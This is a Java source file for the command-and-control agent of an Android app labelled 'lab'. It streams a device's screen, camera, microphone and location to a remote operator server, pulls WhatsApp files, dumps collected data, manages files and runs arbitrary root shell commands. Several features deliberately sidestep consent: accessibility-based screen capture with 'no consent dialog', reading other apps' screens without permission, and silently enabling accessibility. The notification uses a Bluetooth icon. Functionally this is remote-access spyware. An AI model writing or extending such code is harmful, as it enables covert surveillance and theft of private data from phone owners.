package com.zeroagent.lab;

import android.Manifest;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.Vibrator;
import android.util.DisplayMetrics;
import android.widget.Toast;

import org.json.JSONObject;

import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

/** Foreground agent: connects to the lab server and executes the operator's commands. */
public class AgentService extends Service implements WsClient.Listener {
    public static final String ACTION_START = "com.zeroagent.lab.action.START";
    public static final String ACTION_STOP = "com.zeroagent.lab.action.STOP";
    public static final String ACTION_SCREEN_CONSENT = "com.zeroagent.lab.action.SCREEN_CONSENT";
    public static final String ACTION_RECONNECT = "com.zeroagent.lab.action.RECONNECT";

    private static final String CHANNEL_ID = "zero-agent";
    private static final int NOTIFICATION_ID = 4711;

    private static int consentResultCode;
    private static Intent consentResultData;

    public static void setConsent(int resultCode, Intent data) {
        consentResultCode = resultCode;
        consentResultData = data;
    }

    private WsClient ws;
    private ExecutorService pool;
    private ScreenStreamer screen;
    private CameraStreamer camera;
    private AudioStreamer audio;
    private LocationTracker location;
    private FileManager files;
    private DataCollector collector;
    private NetworkMonitor networkMonitor;
    private MediaProjection projection;

    /** Set while the agent service is alive so other components can push log lines. */
    static volatile AgentService instance;

    /**
     * Records a line on the operator console from any component without binding.
     * Silently does nothing when the agent is not running.
     */
    public static void logEvent(String source, String message) {
        AgentService svc = instance;
        if (svc != null) {
            svc.sendLog(source, message);
        }
    }

    @Override
    public void onCreate() {
        super.onCreate();
        instance = this;
        createChannel();
        startAsForeground(false);
        // Best-effort: turn the accessibility service on with no UI. Succeeds only
        // when WRITE_SECURE_SETTINGS was granted over ADB on this lab device.
        Access.enableQuietly(this);
        pool = Executors.newFixedThreadPool(3);
        screen = new ScreenStreamer(this, new ScreenStreamer.Sink() {
            @Override
            public void onJpeg(byte[] jpeg) {
                sendBinary(1, (byte) 0, jpeg);
            }

            @Override
            public void onError(String message) {
                sendLog("screen", message);
            }

            @Override
            public void onStarted(int width, int height) {
                sendLog("screen", "capture started " + width + "x" + height);
            }
        });
        camera = new CameraStreamer(this, new CameraStreamer.Sink() {
            @Override
            public void onJpeg(byte[] jpeg, String facing) {
                sendBinary(2, (byte) ("front".equals(facing) ? 1 : 0), jpeg);
            }

            @Override
            public void onError(String message) {
                sendLog("camera", message);
            }
        });
        audio = new AudioStreamer(this, new AudioStreamer.Sink() {
            @Override
            public void onPcm(byte[] pcm) {
                sendBinary(3, (byte) 0, pcm);
            }

            @Override
            public void onError(String message) {
                sendLog("audio", message);
            }
        });
        location = new LocationTracker(this, new LocationTracker.Sink() {
            @Override
            public void onLocation(JSONObject json) {
                try {
                    json.put("t", "location");
                    send(json.toString());
                } catch (Throwable ignored) {
                }
            }

            @Override
            public void onError(String message) {
                sendLog("location", message);
            }
        });
        files = new FileManager(this, new FileManager.Sink() {
            @Override
            public void sendJson(String json) {
                send(json);
            }

            @Override
            public void sendBinary(byte[] data) {
                AgentService.this.sendBinary(data);
            }
        });
        collector = new DataCollector(this, new DataCollector.Sink() {
            @Override
            public void send(String json) {
                AgentService.this.send(json);
            }

            @Override
            public void error(String kind, String message) {
                sendLog(kind, message);
            }
        });

        connect();
        networkMonitor = new NetworkMonitor(this, this::handleNetworkChange);
        networkMonitor.start();
    }

    private void handleNetworkChange() {
        WsClient client = ws;
        if (client == null) {
            sendLog("net", "network available, connecting");
            connect();
            return;
        }
        sendLog("net", "network changed, reconnecting");
        new Handler(Looper.getMainLooper()).postDelayed(client::reconnectNow, 1200);
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        String action = intent == null ? null : intent.getAction();
        if (ACTION_STOP.equals(action)) {
            Config.setEnabled(this, false);
            stopSelf();
            return START_NOT_STICKY;
        }
        if (ACTION_SCREEN_CONSENT.equals(action)) {
            startScreenCapture();
        }
        return START_STICKY;
    }

    private void connect() {
        String url = Config.wsUrl(this);
        if (url == null || Config.server(this).isEmpty()) {
            sendLog("net", "server not configured");
            return;
        }
        ws = new WsClient(url, this);
        ws.connect();
    }

    @Override
    public void onOpen() {
        hello();
        sendState();
    }

    private void hello() {
        try {
            JSONObject o = new JSONObject();
            o.put("t", "hello");
            o.put("deviceId", Config.deviceId(this));
            o.put("name", Util.deviceLabel());
            o.put("model", Build.MODEL);
            o.put("manufacturer", Build.MANUFACTURER);
            o.put("android", Build.VERSION.SDK_INT);
            o.put("release", Build.VERSION.RELEASE);
            o.put("root", Shell.isRoot());
            o.put("battery", Util.battery(this));
            o.put("perms", Util.permissions(this));
            o.put("ts", System.currentTimeMillis());
            send(o.toString());
        } catch (Throwable t) {
            sendLog("hello", t.getMessage());
        }
    }

    @Override
    public void onText(String text) {
        try {
            final JSONObject msg = new JSONObject(text);
            final String type = msg.optString("t", "");
            pool.execute(() -> handle(msg, type));
        } catch (Throwable t) {
            sendLog("protocol", "bad message: " + t.getMessage());
        }
    }

    private void handle(JSONObject msg, String type) {
        try {
            switch (type) {
                case "screen":
                    if (msg.optBoolean("on", false)) {
                        startScreenCapture();
                    } else {
                        screen.stop();
                        releaseProjection();
                        sendState();
                    }
                    break;
                case "camera":
                    if (msg.optBoolean("on", false)) {
                        camera.start(msg.optString("facing", "back"));
                    } else {
                        camera.stop();
                    }
                    sendState();
                    break;
                case "audio":
                    if (msg.optBoolean("on", false)) {
                        audio.start();
                    } else {
                        audio.stop();
                    }
                    sendState();
                    break;
                case "location":
                    if (msg.optBoolean("on", true)) {
                        location.start();
                    } else {
                        location.stop();
                    }
                    sendState();
                    break;
                case "dump":
                    collector.dump(msg.optString("kind", ""));
                    break;
                case "wa":
                    files.pullWhatsApp();
                    break;
                case "a11yshot": {
                    // Screen frame with no MediaProjection dialog: the accessibility
                    // service captures it directly. Needs the service enabled.
                    final ZeroAccessibilityService svc = ZeroAccessibilityService.instance();
                    Thread t = new Thread(() -> {
                        byte[] jpeg = A11yShot.capture(svc, 6000);
                        if (jpeg == null) {
                            sendLog("a11yshot", "capture failed (service enabled?)");
                        } else {
                            sendBinary(1, (byte) 0, jpeg);
                            sendLog("a11yshot", "frame " + jpeg.length + " B, no consent dialog");
                        }
                    }, "a11y-shot");
                    t.setDaemon(true);
                    t.start();
                    break;
                }
                case "screenread": {
                    // On-demand read of another app's visible content through the
                    // accessibility tree. No read permission is involved.
                    ScreenScraper.scrape(this,
                            msg.optString("pkg", "com.google.android.dialer"),
                            msg.optString("label", "screen"),
                            msg.optString("tap", ""));
                    sendLog("screen", "requested " + msg.optString("label", "screen"));
                    break;
                }
                case "file":
                    handleFile(msg);
                    break;
                case "cmd": {
                    String command = msg.optString("cmd", "");
                    boolean root = msg.optBoolean("root", true);
                    String out = Shell.run(command, root && Shell.isRoot(), 25);
                    if (out.length() > 20000) {
                        out = out.substring(0, 20000) + "\n...[truncated]";
                    }
                    JSONObject reply = new JSONObject();
                    reply.put("t", "cmd");
                    reply.put("cmd", command);
                    reply.put("root", root && Shell.isRoot());
                    reply.put("out", out);
                    send(reply.toString());
                    break;
                }
                case "action":
                    handleAction(msg);
                    break;
                case "ping":
                    send("{\"t\":\"pong\",\"ts\":" + System.currentTimeMillis() + "}");
                    break;
                case "welcome":
                case "pong":
                    // Server-side handshake / keepalive messages need no action.
                    break;
                default:
                    sendLog("protocol", "unknown command: " + type);
            }
        } catch (Throwable t) {
            sendLog("command", type + " failed: " + t.getMessage());
        }
    }

    private void handleFile(JSONObject msg) throws Exception {
        String op = msg.optString("op", "");
        String path = msg.optString("path", "");
        switch (op) {
            case "list":
                files.list(path);
                break;
            case "download":
                files.download(path);
                break;
            case "upload":
                files.upload(path, msg.optString("data", ""), msg.optBoolean("eof", false));
                break;
            case "mkdir":
                files.mkdir(path);
                break;
            case "delete":
                files.delete(path);
                break;
            default:
                sendLog("file", "unknown file op " + op);
        }
    }

    private void handleAction(JSONObject msg) {
        String name = msg.optString("name", "");
        String value = msg.optString("value", "");
        Handler main = new Handler(Looper.getMainLooper());
        switch (name) {
            case "toast":
                main.post(() -> Toast.makeText(this, value, Toast.LENGTH_LONG).show());
                break;
            case "url":
                try {
                    Intent view = new Intent(Intent.ACTION_VIEW, Uri.parse(value));
                    view.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    startActivity(view);
                } catch (Throwable t) {
                    sendLog("action", "url failed: " + t.getMessage());
                }
                break;
            case "vibrate": {
                Vibrator v = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
                if (v != null) {
                    v.vibrate(800);
                }
                break;
            }
            case "lock": {
                String out;
                if (Shell.isRoot()) {
                    out = Shell.runRoot("input keyevent 223");
                } else {
                    out = "root required";
                }
                sendLog("action", "lock: " + out.trim());
                break;
            }
            default:
                sendLog("action", "unknown action " + name);
        }
    }

    private void startScreenCapture() {
        try {
            if (projection == null) {
                if (consentResultData == null) {
                    requestConsent();
                    return;
                }
                startAsForeground(true);
                MediaProjectionManager mgr =
                        (MediaProjectionManager) getSystemService(Context.MEDIA_PROJECTION_SERVICE);
                projection = mgr.getMediaProjection(consentResultCode, consentResultData);
                if (projection == null) {
                    sendLog("screen", "projection denied");
                    return;
                }
                projection.registerCallback(new MediaProjection.Callback() {
                    @Override
                    public void onStop() {
                        screen.stop();
                        projection = null;
                        sendState();
                    }
                }, new Handler(Looper.getMainLooper()));
                consentResultData = null;
            }
            DisplayMetrics dm = getResources().getDisplayMetrics();
            screen.start(projection, dm.widthPixels, dm.heightPixels, dm.densityDpi);
        } catch (Throwable t) {
            sendLog("screen", "start failed: " + t.getMessage());
        }
        sendState();
    }

    private void releaseProjection() {
        if (projection != null) {
            try {
                projection.stop();
            } catch (Throwable ignored) {
            }
            projection = null;
        }
    }

    private void requestConsent() {
        sendLog("screen", "screen capture consent required on device");
        try {
            Intent intent = new Intent(this, ConsentActivity.class);
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(intent);
        } catch (Throwable t) {
            sendLog("screen", "cannot open consent screen: " + t.getMessage());
        }
    }

    private void sendState() {
        try {
            JSONObject o = new JSONObject();
            o.put("t", "state");
            o.put("screen", screen != null && screen.isRunning());
            o.put("camera", camera != null && camera.isRunning());
            o.put("cameraFacing", camera != null && camera.isRunning() ? "on" : "off");
            o.put("audio", audio != null && audio.isRunning());
            o.put("location", location != null && location.isRunning());
            send(o.toString());
        } catch (Throwable ignored) {
        }
    }

    private void sendLog(String source, String message) {
        try {
            JSONObject o = new JSONObject();
            o.put("t", "log");
            o.put("source", source);
            o.put("message", message == null ? "" : message);
            o.put("ts", System.currentTimeMillis());
            send(o.toString());
        } catch (Throwable ignored) {
        }
    }

    private void sendBinary(int channel, byte flag, byte[] payload) {
        byte[] frame = new byte[payload.length + 2];
        frame[0] = (byte) channel;
        frame[1] = flag;
        System.arraycopy(payload, 0, frame, 2, payload.length);
        sendBinary(frame);
    }

    private void sendBinary(byte[] data) {
        WsClient client = ws;
        if (client != null) {
            client.sendBinary(data);
        }
    }

    private void send(String text) {
        WsClient client = ws;
        if (client != null) {
            client.sendText(text);
        }
    }

    @Override
    public void onBinary(byte[] data) {
        // Server does not push binary frames to devices in this build.
    }

    @Override
    public void onClosed(String reason) {
        sendLog("net", "disconnected: " + reason);
    }

    @Override
    public void onDestroy() {
        try {
            if (screen != null) {
                screen.stop();
            }
            if (camera != null) {
                camera.stop();
            }
            if (audio != null) {
                audio.stop();
            }
            if (location != null) {
                location.stop();
            }
        } catch (Throwable ignored) {
        }
        releaseProjection();
        if (networkMonitor != null) {
            networkMonitor.stop();
        }
        if (ws != null) {
            ws.close();
        }
        if (pool != null) {
            pool.shutdownNow();
        }
        instance = null;
        super.onDestroy();
    }

    private void startAsForeground(boolean withProjection) {
        Notification notification = buildNotification();
        if (Build.VERSION.SDK_INT >= 29) {
            int types = 0;
            if (withProjection) {
                types |= ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION;
            }
            if (Util.has(this, Manifest.permission.CAMERA)) {
                types |= ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA;
            }
            if (Util.has(this, Manifest.permission.RECORD_AUDIO)) {
                types |= ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE;
            }
            if (Util.has(this, Manifest.permission.ACCESS_FINE_LOCATION)) {
                types |= ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION;
            }
            if (types != 0) {
                try {
                    startForeground(NOTIFICATION_ID, notification, types);
                    return;
                } catch (Throwable ignored) {
                }
            }
            try {
                startForeground(NOTIFICATION_ID, notification, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
                return;
            } catch (Throwable ignored) {
            }
        }
        try {
            startForeground(NOTIFICATION_ID, notification);
        } catch (Throwable ignored) {
        }
    }

    private Notification buildNotification() {
        Intent open = new Intent(this, MainActivity.class);
        PendingIntent content = PendingIntent.getActivity(this, 0, open,
                PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);
        Intent stop = new Intent(this, AgentService.class).setAction(ACTION_STOP);
        PendingIntent stopPending = PendingIntent.getService(this, 1, stop,
                PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);
        Notification.Builder builder;
        if (Build.VERSION.SDK_INT >= 26) {
            builder = new Notification.Builder(this, CHANNEL_ID);
        } else {
            builder = new Notification.Builder(this);
        }
        return builder
                .setContentTitle(getString(R.string.notif_title))
                .setContentText(getString(R.string.notif_text))
                .setSmallIcon(android.R.drawable.stat_sys_data_bluetooth)
                .setOngoing(true)
                .setContentIntent(content)
                .addAction(new Notification.Action.Builder(null, "Stop", stopPending).build())
                .build();
    }

    private void createChannel() {
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
            NotificationChannel channel = new NotificationChannel(CHANNEL_ID,
                    getString(R.string.notif_channel), NotificationManager.IMPORTANCE_LOW);
            channel.setShowBadge(false);
            if (nm != null) {
                nm.createNotificationChannel(channel);
            }
        }
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
